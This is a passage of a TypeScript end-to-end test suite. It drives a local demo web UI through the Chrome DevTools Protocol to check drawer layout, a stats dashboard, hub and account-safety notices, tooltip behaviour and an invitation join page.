        for (const label of ["Threads (22)", "Enter", "Start", "Stop", "Change session", "Remove"]) {
          const btn = document.createElement("button");
          btn.type = "button";
          btn.className = label === "Enter" ? "btn-gold sm" : "btn-subtle sm";
          btn.textContent = label;
          actions.append(btn);
        }
      })()`);
      for (const vp of [
        { width: 1440, height: 900 },
        { width: 960, height: 780 },
        { width: 740, height: 780 },
      ]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width: vp.width,
          height: vp.height,
          deviceScaleFactor: 1,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${vp.width}`);
        await cdp.drawerOpened();
        const crowdedAudit = await cdp.eval<{
          ovHeight: number;
          txHeight: number;
          closeInside: boolean;
          closeWidth: number;
          noActionsOverlap: boolean;
        }>(`(() => {
          const drawer = document.getElementById("seat-drawer").getBoundingClientRect();
          const ov = document.getElementById("drawer-tab-overview").getBoundingClientRect();
          const tx = document.getElementById("drawer-tab-transcript").getBoundingClientRect();
          const actions = document.getElementById("drawer-actions").getBoundingClientRect();
          const close = document.getElementById("drawer-close").getBoundingClientRect();
          return {
            ovHeight: Math.round(ov.height),
            txHeight: Math.round(tx.height),
            closeInside: close.right <= drawer.right - 12 && close.left >= drawer.left,
            closeWidth: Math.round(close.width),
            noActionsOverlap: actions.right <= close.left + 1,
          };
        })()`);
        assert.ok(
          crowdedAudit.ovHeight <= 34 && crowdedAudit.txHeight <= 34,
          `tabs wrapped at ${vp.width}px: ${JSON.stringify(crowdedAudit)}`,
        );
        assert.equal(
          crowdedAudit.closeInside,
          true,
          `close button clipped at ${vp.width}px: ${JSON.stringify(crowdedAudit)}`,
        );
        assert.ok(
          crowdedAudit.closeWidth >= 26,
          `close button squished at ${vp.width}px: ${JSON.stringify(crowdedAudit)}`,
        );
        assert.equal(
          crowdedAudit.noActionsOverlap,
          true,
          `actions overlapped close button at ${vp.width}px: ${JSON.stringify(crowdedAudit)}`,
        );
      }

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("shows local-seat 24h summary in Seat Drawer, separates while free vs waited for a turn in Ops Stats, notes clamped 7d log horizon, and keeps collaborators unnamed (#897)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"orch\"]') !== null && document.querySelector('#territory-graph [data-seat=\"bench\"]') !== null",
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      // 1. Remote seat (`@bench` on `linux-box`) keeps `#drawer-stats-sec` hidden
      await cdp.clickReal('#territory-graph [data-seat="bench"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await new Promise((r) => setTimeout(r, 120));
      const remoteHidden = await cdp.eval<boolean>(
        'document.getElementById("drawer-stats-sec")?.hidden ?? true',
      );
      assert.equal(remoteHidden, true, "remote seat must not show local-computer stats summary");
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // 2. Local seat (`@copy` on `alice-laptop`) shows 1-row Last 24h summary and jumps to Ops -> Stats
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && !document.getElementById("drawer-stats-sec").hidden',
      );
      const drawerSummary = await cdp.eval<string>(
        'document.getElementById("drawer-stats-sec")?.textContent ?? ""',
      );
      assert.ok(
        drawerSummary.includes("Last 24h") &&
          drawerSummary.includes("while free") &&
          drawerSummary.includes("answered in"),
        `expected 24h local-seat summary in drawer, got: ${drawerSummary}`,
      );

      await cdp.click("#drawer-open-stats-btn");
      await cdp.waitFor(
        'document.getElementById("seat-drawer").hidden && !document.getElementById("view-dev").hidden && document.querySelector("#stats-body .stats-table") !== null',
      );
      const fleetStats = await cdp.eval<{
        scope: string;
        body: string;
        hasKpi: boolean;
        hasActivity: boolean;
        hasZeroBucket: boolean;
        hasUnknownBucket: boolean;
        hasLatency: boolean;
        hasSpent: boolean;
        hasSparkline: boolean;
        hasInlineStyles: boolean;
        overflowX: number;
        clearsRunLog: boolean;
      }>(`(() => {
        const root = document.getElementById("stats-body");
        const statsRect = document.getElementById("stats-panel")?.getBoundingClientRect();
        const bodyRect = root?.getBoundingClientRect();
        const logRect = document.querySelector(".log-panel")?.getBoundingClientRect();
        return {
          scope: document.getElementById("stats-scope")?.textContent ?? "",
          body: root?.textContent ?? "",
          hasKpi: root?.querySelector(".stats-kpi-grid") !== null,
          hasActivity: root?.querySelector(".stats-activity-svg") !== null,
          hasZeroBucket: root?.querySelector('.stats-activity-svg [data-bucket-kind="zero"]') !== null,
          hasUnknownBucket: root?.querySelector('.stats-activity-svg [data-bucket-kind="unknown"]') !== null,
          hasLatency: root?.querySelector(".stats-latency-svg") !== null,
          hasSpent: root?.querySelector(".stats-spent-card") !== null,
          hasSparkline: root?.querySelector(".stats-spark-svg") !== null,
          hasInlineStyles: root?.querySelector("[style]") !== null,
          overflowX: document.documentElement.scrollWidth - document.documentElement.clientWidth,
          clearsRunLog:
            statsRect !== undefined && bodyRect !== undefined && logRect !== undefined
              ? statsRect.bottom <= logRect.top + 1 &&
                bodyRect.bottom <= statsRect.bottom + 1 &&
                bodyRect.bottom <= logRect.top + 1
              : true,
        };
      })()`);
      assert.match(
        fleetStats.scope,
        /line my-fleet, the last 24 hours, seats on this computer · from /,
      );
      assert.equal(fleetStats.hasKpi, true, "Stats dashboard renders top KPI strip");
      assert.equal(fleetStats.hasActivity, true, "Stats dashboard renders Activity over time SVG");
      assert.equal(fleetStats.hasZeroBucket, true, "Activity chart marks explicit 0 buckets");
      assert.equal(fleetStats.hasUnknownBucket, true, "Activity chart marks unknown/off buckets");
      assert.equal(
        fleetStats.hasLatency,
        true,
        "Stats dashboard renders Delivery vs turn wait SVG",
      );
      assert.equal(fleetStats.hasSpent, true, "Stats dashboard renders Seat time breakdown");
      assert.equal(fleetStats.hasSparkline, true, "Seat rows render inline activity sparklines");
      assert.equal(
        fleetStats.hasInlineStyles,
        false,
        "Stats dashboard uses zero inline styles (CSP)",
      );
      assert.equal(fleetStats.overflowX, 0, "Stats dashboard must not overflow horizontally");
      assert.equal(
        fleetStats.clearsRunLog,
        true,
        "Stats dashboard must expand cleanly without overlapping Run log below it",
      );
      assert.ok(fleetStats.body.includes("While free"), fleetStats.body);
      assert.ok(fleetStats.body.includes("Waited for a turn"), fleetStats.body);
      assert.ok(fleetStats.body.includes("Answered in"), fleetStats.body);
      assert.ok(
        fleetStats.body.includes(
          "while free: how fast batolin is; 1.5 s of it is kept on purpose, for more to go along.",
        ),
        fleetStats.body,
      );
      await cdp.screenshot("stats-v2-24h");

      // 3. Selecting 7d surfaces the clamped log retention horizon banner, local-midnight daily bars, and answered_partial note
      await cdp.click('#stats-windows button[data-stats-win="7d"]');
      await cdp.waitFor('document.querySelector("#stats-body .stats-kept-banner") !== null');
      const sevenDay = await cdp.eval<{
        keptBanner: string;
        chartMode: string | null;
        body: string;
      }>(`(() => ({
        keptBanner: document.querySelector("#stats-body .stats-kept-banner")?.textContent ?? "",
        chartMode: document.querySelector("#stats-body .stats-activity-svg")?.getAttribute("data-chart-mode") ?? null,
        body: document.getElementById("stats-body")?.textContent ?? "",
      }))()`);
      assert.match(sevenDay.keptBanner, /^The log goes back to .+ only: no more is counted\.$/);
      assert.equal(
        sevenDay.chartMode,
        "local-daily",
        "7d aggregates hourly buckets by local midnight",
      );
      assert.ok(
        sevenDay.body.includes("partial") &&
          sevenDay.body.includes("more answers than are counted"),
        "7d demo exercises answered_partial indicator beside Answered in",
      );
      await cdp.screenshot("stats-v2-7d");

      // 4. Switching to shared `team-line` keeps collaborators' seats collapsed under `other people's seats`
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        '(document.getElementById("stats-scope")?.textContent ?? "").includes("line team-line") && document.querySelector(\'#stats-body [data-has-others="1"]\') !== null',
      );
      const teamBody = await cdp.eval<string>(
        'document.getElementById("stats-body")?.textContent ?? ""',
      );
      assert.ok(teamBody.includes("other people's seats"), teamBody);
      for (const foreignName of ["sam-core", "sam-review", "mia-web", "mia-qa", "mia-docs"]) {
        assert.equal(
          teamBody.includes(foreignName),
          false,
          `shared line Stats must never name foreign seat ${foreignName}`,
        );
      }

      // 5. Upgrade Day-1 payload (`off_ms: null`, 100% `unknown_ms` spent, real counts) + away-step-with-counts
      await cdp.eval(`(() => {
        const origFetch = window.fetch.bind(window);
        window.fetch = async (input, init) => {
          const res = await origFetch(input, init);
          if (typeof init?.body === "string" && init.body.includes('"log.stats"')) {
            const payload = await res.json();
            if (payload?.ok && payload.result && Array.isArray(payload.result.buckets)) {
              const step = payload.result.step_ms || 3600000;
              payload.result.buckets = payload.result.buckets.map((b, idx) => ({
                ...b,
                received: b.received === null ? (idx % 3 === 0 ? 0 : 3) : b.received,
                sent: b.sent === null ? (idx % 3 === 0 ? 0 : 2) : b.sent,
                not_delivered: b.not_delivered === null ? 0 : b.not_delivered,
                off_ms: null,
              }));
              payload.result.seats = (payload.result.seats || []).map((s) => ({
                ...s,
                received_by: Array.isArray(s.received_by)
                  ? s.received_by.map((v) => (v === null ? 1 : v))
                  : s.received_by,
                sent_by: Array.isArray(s.sent_by)
                  ? s.sent_by.map((v) => (v === null ? 1 : v))
                  : s.sent_by,
                spent: {
                  turn_ms: 0,
                  blocked_ms: 0,
                  idle_ms: 0,
                  closed_ms: 0,
                  off_ms: 0,
                  unknown_ms: Math.max(step, payload.result.buckets.length * step),
                },
              }));
            }
            return new Response(JSON.stringify(payload), {
              status: res.status,
              headers: { "content-type": "application/json" },
            });
          }
          return res;
        };
      })()`);
      await cdp.chooseLine("my-fleet");
      await cdp.click('#stats-windows button[data-stats-win="24h"]');
      await cdp.waitFor(
        "document.querySelector('#stats-body .stats-activity-svg[data-chart-mode=\"step\"]') !== null && document.querySelector('#stats-body [data-spent-state=\"all-unknown\"]') !== null",
      );
      const day1Check = await cdp.eval<{
        unknownBuckets: number;
        awayUntracked: string | null;
        spentState: string | null;
        overflowX: number;
        hasInlineStyles: boolean;
        body: string;
      }>(`(() => {
        const root = document.getElementById("stats-body");
        return {
          unknownBuckets: root?.querySelectorAll('.stats-activity-svg [data-bucket-kind="unknown"]').length ?? -1,
          awayUntracked: root?.querySelector('[data-stats-away-untracked]')?.getAttribute("data-stats-away-untracked") ?? null,
          spentState: root?.querySelector('[data-spent-state]')?.getAttribute("data-spent-state") ?? null,
          overflowX: document.documentElement.scrollWidth - document.documentElement.clientWidth,
          hasInlineStyles: root?.querySelector("[style]") !== null,
          body: root?.textContent ?? "",
        };
      })()`);
      assert.equal(
        day1Check.unknownBuckets,
        0,
        "Upgrade Day-1 has zero false unknown-hatch columns",
      );
      assert.equal(day1Check.awayUntracked, "all");
      assert.equal(day1Check.spentState, "all-unknown");
      assert.equal(day1Check.overflowX, 0);
      assert.equal(day1Check.hasInlineStyles, false);
      assert.ok(
        day1Check.body.includes("Seat state time was not recorded before this version ran"),
      );
      await cdp.screenshot("stats-v2-upgrade-day1");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if hub notices (#1004) are not shown across views, auto-dismiss on reload, allow
  // putting away an account-safety notice before opening it with not_you beside it, expose a
  // "Put all away" bulk action, dismiss by anything other than id, fail to show 90-day history,
  // or overflow at 1470px / 420px alongside left_lines and For you.
  it("shows hub notices across views, gates account-safety notices behind open-to-read with not-you beside them, puts away one by id, shows 90d history, and stays overflow-free at 1470px and 420px (#1004)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          window.__noticeDismissCalls = [];
          const origFetch = window.fetch.bind(window);
          window.fetch = async (input, init) => {
            if (typeof init?.body === "string") {
              try {
                const parsed = JSON.parse(init.body);
                if (parsed?.op === "notice.dismiss") {
                  window.__noticeDismissCalls.push(parsed.params);
                }
              } catch {}
            }
            return origFetch(input, init);
          };
          const Real = window.WebSocket;
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "local.follow") window.__localWs = { ws: this, id: m.id };
              } catch {}
              super.send(frame);
            }
          };
          window.__pushLocal = (status) => window.__localWs.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__localWs.id, event: { status } }),
          }));
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1470,
        height: 860,
        deviceScaleFactor: 1,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("hub-notices").hidden && document.querySelector("#hub-notices .hn-list-toggle") !== null',
      );

      // 1. Visible in Board and Ops; zero "Put all away" button; zero auto-dismiss
      for (const view of ["now", "dev"]) {
        await cdp.click(`button[data-view="${view}"]`);
        await cdp.waitFor(`!document.getElementById("view-${view}").hidden`);
        const vis = await cdp.eval<boolean>(
          '!document.getElementById("hub-notices").hidden && document.getElementById("hub-notices").getBoundingClientRect().height > 20',
        );
        assert.equal(vis, true, `hub notices must stay visible in ${view}`);
      }
      await cdp.click('button[data-view="now"]');
      await cdp.waitFor('!document.getElementById("view-now").hidden');

      await cdp.click("#hub-notices .hn-list-toggle");
      await cdp.waitFor('document.querySelectorAll("#hub-notices .hn-item").length === 2');

      const initialAudit = await cdp.eval<{
        dismissCalls: unknown[];
        hasBulkBtn: boolean;
        secDisabled: boolean;
        secHasFullTextBeforeOpen: boolean;
        infoDisabled: boolean;
      }>(`(() => {
        const box = document.getElementById("hub-notices");
        const sec = box.querySelector('[data-notice-id="hn-demo-1"]');
        const info = box.querySelector('[data-notice-id="hn-demo-2"]');
        return {
          dismissCalls: window.__noticeDismissCalls,
          hasBulkBtn: Array.from(box.querySelectorAll("button")).some((b) =>
            /put all away|dismiss all|clear all/i.test(b.textContent ?? ""),
          ),
          secDisabled: Boolean(sec?.querySelector(".hn-dismiss-btn")?.disabled),
          secHasFullTextBeforeOpen: (sec?.textContent ?? "").includes("alice-studio"),
          infoDisabled: Boolean(info?.querySelector(".hn-dismiss-btn")?.disabled),
        };
      })()`);
      assert.deepEqual(initialAudit.dismissCalls, [], "showing notices must never auto-dismiss");
      assert.equal(initialAudit.hasBulkBtn, false, "must never expose a Put all away button");
      assert.equal(initialAudit.secDisabled, true, "account-safety notice disabled before opening");
      assert.equal(initialAudit.secHasFullTextBeforeOpen, false);
      assert.equal(initialAudit.infoDisabled, false);

      // 1b. Closing the top banner hides it without dismissing and leaves a top-right entry with
      // visible count + account-safety cue; clicking that entry brings the notices back.
      await cdp.click("#hub-notices .hn-collapse-btn");
      await cdp.waitFor(
        'document.getElementById("hub-notices").hidden && !document.getElementById("hub-notices-pill").hidden',
      );
      const pillAudit = await cdp.eval<{
        text: string;
        hasWarn: boolean;
        accountSafety: string | undefined;
        width: number;
        dismissCalls: unknown[];
      }>(`(() => {
        const pill = document.getElementById("hub-notices-pill");
        return {
          text: (pill.textContent ?? "").trim(),
          hasWarn: pill.classList.contains("is-warn"),
          accountSafety: pill.dataset.accountSafety,
          width: pill.getBoundingClientRect().width,
          dismissCalls: window.__noticeDismissCalls,
        };
      })()`);
      assert.equal(pillAudit.text, "2", "reopen button must visibly display waiting count");
      assert.equal(
        pillAudit.hasWarn,
        true,
        "reopen button must visibly mark account-safety notices",
      );
      assert.equal(pillAudit.accountSafety, "1");
      assert.ok(pillAudit.width > 20, "reopen button must be visibly laid out");
      assert.deepEqual(pillAudit.dismissCalls, [], "closing banner must never call notice.dismiss");

      await cdp.click("#hub-notices-pill");
      await cdp.waitFor(
        '!document.getElementById("hub-notices").hidden && document.getElementById("hub-notices-pill").hidden && document.querySelectorAll("#hub-notices .hn-item").length === 2',
      );

      // 2. Reloading the page must NEVER auto-dismiss waiting notices
      await cdp.send("Page.reload", {});
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("hub-notices").hidden && document.querySelector("#hub-notices .hn-list-toggle") !== null',
      );
      await cdp.click("#hub-notices .hn-list-toggle");
      await cdp.waitFor('document.querySelectorAll("#hub-notices .hn-item").length === 2');
      assert.deepEqual(
        await cdp.eval<unknown[]>("window.__noticeDismissCalls"),
        [],
        "reload must never auto-dismiss notices",
      );

      // 3. Opening account-safety notice reveals full CLI text + not_you beside it and enables Put away
      await cdp.click('#hub-notices [data-notice-id="hn-demo-1"] .hn-open-btn');
      await cdp.waitFor(
        "document.querySelector('#hub-notices [data-notice-id=\"hn-demo-1\"] .hn-not-you') !== null",
      );
      const openedCheck = await cdp.eval<{
        fullText: string;
        notYouText: string;
        dismissDisabled: boolean;
      }>(`(() => {
        const sec = document.querySelector('#hub-notices [data-notice-id="hn-demo-1"]');
        return {
          fullText: sec.querySelector(".hn-text")?.textContent ?? "",
          notYouText: sec.querySelector(".hn-not-you")?.textContent ?? "",
          dismissDisabled: Boolean(sec.querySelector(".hn-dismiss-btn")?.disabled),
        };
      })()`);
      assert.match(openedCheck.fullText, /device “alice-studio” was registered on your account/);
      assert.match(openedCheck.notYouText, /batolin device list/);
      assert.match(openedCheck.notYouText, /batolin device revoke <name>/);
      assert.equal(openedCheck.dismissDisabled, false);

      // 4. Layout check at BOTH 1470px and 420px alongside left_lines (#1054) and For you (#1056)
      const leftItem = {
        line: "ops-shared",
        owner: "lan:bob",
        at: Math.floor(Date.now() / 1000) - 900,
      };
      await cdp.eval(`window.__pushLocal(${JSON.stringify({ left_lines: [leftItem] })})`);
      await cdp.waitFor('!document.getElementById("ending-lines").hidden');

      for (const width of [1470, 420]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width,
          height: 860,
          deviceScaleFactor: 1,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${width}`);
        const layoutIssues = await cdp.eval<string[]>(`(() => {
          const issues = [];
          if (document.documentElement.scrollWidth > window.innerWidth + 1) {
            issues.push("horizontal overflow " + document.documentElement.scrollWidth + " > " + window.innerWidth);
          }
          const hn = document.getElementById("hub-notices").getBoundingClientRect();
          const el = document.getElementById("ending-lines").getBoundingClientRect();
          if (hn.right > window.innerWidth + 1) issues.push("hub-notices right overflow");
          if (hn.bottom > el.top + 1) issues.push("hub-notices overlaps ending-lines");
          for (const node of document.querySelectorAll("#hub-notices .hn-item, #hub-notices .hn-not-you, #hub-notices button")) {
            const r = node.getBoundingClientRect();
            if (r.width > 0 && (r.left < -1 || r.right > window.innerWidth + 1)) {
              issues.push("child overflows viewport: " + node.className);
            }
          }
          return issues;
        })()`);
        assert.deepEqual(layoutIssues, [], `layout issues at ${width}px`);
      }

      // Restore width & clear injected left_lines before dismiss assertions
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1280,
        height: 860,
        deviceScaleFactor: 1,
        mobile: false,
      });
      await cdp.eval("window.__pushLocal({ left_lines: [] })");
      await cdp.waitFor('document.getElementById("ending-lines").hidden');

      // 5. Put away one at a time by id (never seq)
      await cdp.click('#hub-notices [data-notice-id="hn-demo-1"] .hn-dismiss-btn');
      await cdp.waitFor(
        'document.querySelector(\'#hub-notices [data-notice-id="hn-demo-1"]\') === null && document.querySelectorAll("#hub-notices .hn-item").length === 1',
      );
      assert.deepEqual(await cdp.eval<unknown[]>("window.__noticeDismissCalls"), [
        { ids: ["hn-demo-1"] },
      ]);

      await cdp.click('#hub-notices [data-notice-id="hn-demo-2"] .hn-dismiss-btn');
      await cdp.waitFor('document.getElementById("hub-notices").hidden');
      assert.deepEqual(await cdp.eval<unknown[]>("window.__noticeDismissCalls"), [
        { ids: ["hn-demo-1"] },
        { ids: ["hn-demo-2"] },
      ]);

      // 6. Past 90 days history remains accessible in Ops view even when 0 notices are waiting
      await cdp.click('button[data-view="dev"]');
      await cdp.waitFor(
        '!document.getElementById("view-dev").hidden && !document.getElementById("hub-notices-panel").hidden',
      );
      await cdp.click("#hub-notices-panel .hn-hist-toggle");
      await cdp.waitFor(
        'document.querySelectorAll("#hub-notices-panel .hn-hist-item").length >= 4',
      );
      const historyText = await cdp.eval<string>(
        'document.getElementById("hub-notices-panel")?.textContent ?? ""',
      );
      assert.match(historyText, /alice-studio/);
      assert.match(historyText, /Put away /);
      assert.match(historyText, /Shown /);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if a button's tooltip returns when moving the pointer inside it while its menu or panel
  // is open (covering the first menu item), or fails to return once that menu or panel closes (#1094).
  it("keeps tooltips hidden while a button's menu or panel is open across line menu, popovers, For you, and Threads (#1094)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("for-you-pill").hidden',
      );

      const sweepButtonPoints = async (selector: string) => {
        const pts = await cdp.eval<{ x: number; y: number }[]>(`(() => {
          const el = document.querySelector(${JSON.stringify(selector)});
          if (!el) return [];
          const r = el.getBoundingClientRect();
          const y = r.top + r.height / 2;
          return [
            { x: r.left + Math.min(6, r.width * 0.15), y },
            { x: r.left + r.width * 0.5, y },
            { x: r.right - Math.min(6, r.width * 0.15), y },
          ];
        })()`);
        assert.ok(pts.length === 3, `expected visible button bounds for ${selector}`);
        for (const p of pts) {
          await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: p.x, y: p.y });
        }
      };

      // 1. Line menu (`#line-picker-btn`): hover shows tooltip -> open menu hides it -> moving pointer inside button keeps it hidden -> closing restores tooltip
      await cdp.hoverForUiTooltip("#line-picker-btn", "Switch active line", {
        match: "includes",
        sweepFromEdge: true,
      });

      await cdp.clickReal("#line-picker-btn");
      await cdp.waitFor(
        '!document.getElementById("ui-menu").hidden && document.getElementById("line-picker-btn").getAttribute("aria-expanded") === "true"',
      );
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("ui-tooltip").hidden'),
        true,
        "opening the line menu must hide its tooltip immediately",
      );

      // Move pointer across dot, label, and chevron inside #line-picker-btn while #ui-menu is open
      await sweepButtonPoints("#line-picker-btn");
      await new Promise((r) => setTimeout(r, 120));
      const menuOpenAudit = await cdp.eval<{
        tipHidden: boolean;
        nativeTitle: string | null;
        firstItemClickable: boolean;
      }>(`(() => {
        const tip = document.getElementById("ui-tooltip");
        const btn = document.getElementById("line-picker-btn");
        const first = document.querySelector("#ui-menu .ui-menu-item");
        const fr = first ? first.getBoundingClientRect() : null;
        const hit = fr ? document.elementFromPoint(fr.left + fr.width / 2, fr.top + fr.height / 2) : null;
        return {
          tipHidden: Boolean(tip?.hidden),
          nativeTitle: btn?.getAttribute("title") ?? null,
          firstItemClickable: first !== null && hit !== null && first.contains(hit),
        };
      })()`);
      assert.equal(
        menuOpenAudit.tipHidden,
        true,
        "moving pointer inside #line-picker-btn must not re-show #ui-tooltip over #ui-menu",
      );
      assert.equal(
        menuOpenAudit.nativeTitle,
        null,
        "native title attribute must stay suppressed while pointer rests on expanded button",
      );
      assert.equal(
        menuOpenAudit.firstItemClickable,
        true,
        "first item of #ui-menu must remain unobstructed",
      );

      // Close #ui-menu via Escape, move away and back -> tooltip works again
      await cdp.eval(
        'window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }))',
      );
      await cdp.waitFor(
        'document.getElementById("ui-menu").hidden && document.getElementById("line-picker-btn").getAttribute("aria-expanded") === "false"',
      );
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: 10, y: 200 });
      await cdp.hoverForUiTooltip("#line-picker-btn", "Switch active line", {
        match: "includes",
        sweepFromEdge: true,
      });

      // 2. Other buttons that open popovers / panels / drawers: #history-toggle-btn, #for-you-pill, #board-threads-btn
      for (const spec of [
        {
          btn: "#history-toggle-btn",
          openCond: '!document.getElementById("history-popover").hidden',
          closeCond: 'document.getElementById("history-popover").hidden',
        },
        {
          btn: "#for-you-pill",
          openCond: 'document.querySelector("#triage-dock .triage-stack") !== null',
          closeCond: 'document.querySelector("#triage-dock .triage-stack") === null',
        },
        {
          btn: "#board-threads-btn",
          openCond: '!document.getElementById("board-threads-drawer").hidden',
          closeCond: 'document.getElementById("board-threads-drawer").hidden',
        },
      ]) {
        await cdp.clickReal(spec.btn);
        await cdp.waitFor(
          `${spec.openCond} && document.querySelector(${JSON.stringify(spec.btn)})?.getAttribute("aria-expanded") === "true"`,
        );
        await sweepButtonPoints(spec.btn);
        await new Promise((r) => setTimeout(r, 80));
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("ui-tooltip").hidden'),
          true,
          `tooltip must stay hidden while ${spec.btn} panel is open`,
        );
        await cdp.clickReal(spec.btn);
        await cdp.waitFor(
          `${spec.closeCond} && document.querySelector(${JSON.stringify(spec.btn)})?.getAttribute("aria-expanded") === "false"`,
        );
      }

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if the page an invitation is answered on comes with a button chosen, Enter answers it, the
  // session that does not ask can be chosen without the tick, or the check code is not shown after.
  it("an invitation: read, ticked, clicked, and the check code (#1117)", async () => {
    const invite = writeInvite({
      id: Buffer.alloc(16, 1).toString("base64url"),
      origin: "https://192.168.1.5:7443",
      fingerprint: Buffer.alloc(32, 3).toString("base64url"),
      ...{ from: "lin", name: "mick", line: "apps", prefix: "mick-" },
      open: { match: ["lin-desk"], to: "mick-desk", wake: true },
      expires: Date.now() + 3600_000,
    });
    let ask: Ask | null = null;
    let clock = Date.now();
    let url = "";
    const o: ConstructorParameters<typeof JoinAsks>[0] = {
      now: () => clock,
      wait: {
        current: () => ask,
        agree: async (text, { seat, session }) => {
          const invitation = readInvite(text);
          const until = invitation.expires;
          const code = { checkCode: "EV2F6-9YDAX" };
          const mine: Ask = {
            ...{ state: "waiting", invitation, seat, session, asked: clock, until, ...code },
          };
          ask = mine;
          return mine;
        },
        answer: async () => ask,
        carried: () => {},
      },
      lines: () => ["default"],
      takesPart: () => false,
      place: () => "here",
      knownNotBy: () => null,
      registered: () => null,
      deviceName: () => "bogon",
      assets: joinAssets,
      render: (view, failure) => joinPageOf(view, "zh", { failure }),
      open: async (at) => {
        url = at;
        return () => {};
      },
      log: () => {},
    };
    const from = { key: "claude s1", name: "work", directory: "/w/apps", asks: false };
    const size = { width: 1360, height: 1000, deviceScaleFactor: 2, mobile: false };
    // As most people see it: not known whether the session asks, and nothing to tick.
    const plain = new JoinAsks(o);
    await plain.ask(invite, { ...from, asks: null });
    const seen = await openPage(url);
    try {
      await seen.cdp.waitFor('document.querySelectorAll(".join-buttons button").length === 3');
      await seen.cdp.send("Emulation.setDeviceMetricsOverride", size);
      await seen.cdp.screenshot("join-1-offered");
      assert.equal(await seen.cdp.eval('document.querySelector(".join-sure")'), null);
      assert.equal(
        await seen.cdp.eval(`(() => {
          const styles = [...document.querySelectorAll(".join-buttons button")].map((b) => {
            const cs = getComputedStyle(b);
            return [cs.backgroundColor, cs.borderTopColor, cs.color, cs.fontWeight].join("|");
          });
          return new Set(styles).size;
        })()`),
        1,
      );
      await seen.cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 375,
        height: 812,
        deviceScaleFactor: 2,
        mobile: true,
      });
      assert.equal(
        await seen.cdp.eval("document.documentElement.scrollWidth <= window.innerWidth"),
        true,
      );
    } finally {
      await closePage(seen.cdp, seen.targetId);
      await plain.close();
    }
    const asks = new JoinAsks(o);
    await asks.ask(invite, from);
    const { cdp, targetId } = await openPage(url);
    try {
      await cdp.waitFor('document.querySelectorAll(".join-buttons button").length === 3');
      await cdp.send("Emulation.setDeviceMetricsOverride", size);
      await cdp.screenshot("join-1-never-asks");
      const first = ".join-buttons button:first-child";
      assert.equal(await cdp.eval("document.activeElement === document.body"), true);
      const enter = { key: "Enter", code: "Enter", windowsVirtualKeyCode: 13 };
      await cdp.send("Input.dispatchKeyEvent", { type: "keyDown", ...enter });
      await cdp.send("Input.dispatchKeyEvent", { type: "keyUp", ...enter });
      assert.equal(await cdp.eval(`document.querySelector("${first}").disabled`), true);
      await cdp.clickReal(first);
      assert.equal(ask, null);
      await cdp.clickReal(".join-sure input");
      await cdp.send("Input.dispatchKeyEvent", { type: "keyDown", ...enter });
      await cdp.send("Input.dispatchKeyEvent", { type: "keyUp", ...enter });
      assert.equal(ask, null);
      await cdp.clickReal(first);
      await cdp.waitFor('document.querySelector(".join-code") !== null');
      assert.match(
        await cdp.eval("document.querySelector('.join-code').textContent"),
        /EV2F6-9YDAX/,
      );
      assert.deepEqual(
        await cdp.eval(
          "[...document.querySelectorAll('.join-code-group')].map((n) => n.textContent)",
        ),
        ["EV2F6", "9YDAX"],
      );
      assert.equal(await cdp.eval("document.querySelector('.join-live-card') !== null"), true);
      assert.equal((ask as Ask | null)?.seat, true);
